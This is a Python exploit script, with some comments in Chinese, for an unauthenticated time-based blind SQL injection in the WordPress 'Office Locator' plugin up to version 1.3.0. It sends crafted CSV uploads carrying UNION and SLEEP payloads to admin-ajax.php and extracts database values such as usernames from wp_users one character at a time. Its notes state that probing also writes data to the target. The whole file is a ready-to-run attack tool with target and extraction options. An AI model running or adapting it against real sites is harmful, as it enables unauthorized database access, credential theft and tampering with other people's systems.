#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WordPress Office Locator <= 1.3.0 - unauthenticated time-based SQL injection
sink: admin/includes/class-offices-functions.php:437
      SELECT post_id FROM {$wpdb->postmeta}
      WHERE meta_key = 'unique_id' AND meta_value = '".$unique_id."'
hook: add_action('wp_ajax_nopriv_import_post_address', ...)  (line 46, no nonce / no capability)

Usage:
    python3 office_locator_import_post_address_sqli.py -u https://target.example
    python3 office_locator_import_post_address_sqli.py -u https://target.example --extract user_login

Notes:
    - 文件字段必须以 Content-Type: text/csv 发出，文件名随意。
    - CSV 必须带表头行，否则 handler 提前返回 {"error":"error"}。
    - 注入点无回显/无报错，只能时间盲注。
    - 该 action 同时会写 offices 文章，跑探测本身就会改目标数据。
"""
import argparse
import statistics
import string
import sys
import time

import requests

HEADER = "unique_id,title,name,phone,fax,email,address,city,state,country,zip"


def payload_csv(unique_id: str) -> bytes:
    # unique_id 原样进入 meta_value = '...'
    return (HEADER + "\n" + '"' + unique_id.replace('"', '""') + '",,,,,,,,,' + "\n").encode()


def send(base: str, unique_id: str, timeout: int = 30):
    url = base.rstrip("/") + "/wp-admin/admin-ajax.php"
    files = {
        "upload_csv_file": ("x.csv", payload_csv(unique_id), "text/csv"),
    }
    t0 = time.time()
    r = requests.post(url, data={"action": "import_post_address"},
                      files=files, timeout=timeout, verify=False)
    return r, time.time() - t0


def baseline(base: str, n: int = 3) -> float:
    samples = []
    for _ in range(n):
        _, dt = send(base, "probe_no_sleep")
        samples.append(dt)
    return statistics.median(samples)


def blind_true(base: str, cond_sql: str, delay: int = 6) -> bool:
    """cond_sql: SQL boolean expression, e.g. (SELECT user_login FROM wp_users LIMIT 1)='admin'"""
    pl = "x' UNION SELECT IF(%s,SLEEP(%d),0)-- -" % (cond_sql, delay)
    _, dt = send(base, pl, timeout=delay + 25)
    print("[*] %s -> %.2fs" % (cond_sql[:70], dt))
    return dt >= delay * 0.75


def extract(base: str, expr: str, charset=None, maxlen: int = 64) -> str:
    """expr: SQL expression yielding a string, e.g. user_login FROM wp_users LIMIT 1 is spelled as
    (SELECT user_login FROM wp_users LIMIT 1)"""
    charset = charset or (string.ascii_lowercase + string.digits + "_-.@$")
    out = ""
    for i in range(1, maxlen + 1):
        found = None
        for ch in charset:
            cond = "ASCII(SUBSTRING((%s),%d,1))=%d" % (expr, i, ord(ch))
            if blind_true(base, cond):
                found = ch
                break
        if found is None:
            break
        out += found
        print("[+] %s = %s" % (expr, out))
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--extract", help="SQL subquery to dump, e.g. 'SELECT user_login FROM wp_users LIMIT 1'")
    ap.add_argument("--delay", type=int, default=6)
    a = ap.parse_args()
    requests.packages.urllib3.disable_warnings()

    print("[*] baseline ...")
    b = baseline(a.url)
    print("[*] baseline median = %.2fs" % b)

    print("[*] step1: control + UNION probe")
    r, dt = send(a.url, "x' UNION SELECT 1 WHERE 1=1-- -")
    print("    status=%s body=%r time=%.2fs" % (r.status_code, r.text[:200], dt))
    if '"update_count":1' not in r.text:
        print("[!] UNION row not used as post_id -> injection path not confirmed (check version/CSV header)")

    print("[*] step2: SLEEP probe")
    r, dt = send(a.url, "x' UNION SELECT SLEEP(%d)-- -" % a.delay, timeout=a.delay + 25)
    print("    status=%s body=%r time=%.2fs" % (r.status_code, r.text[:200], dt))
    if dt < a.delay * 0.75:
        print("[!] no delay -> NOT vulnerable")
        sys.exit(1)
    print("[+] time-based blind SQLi confirmed")

    if a.extract:
        print("[*] extracting: %s" % a.extract)
        print("[+] result = %r" % extract(a.url, a.extract))


if __name__ == "__main__":
    main()
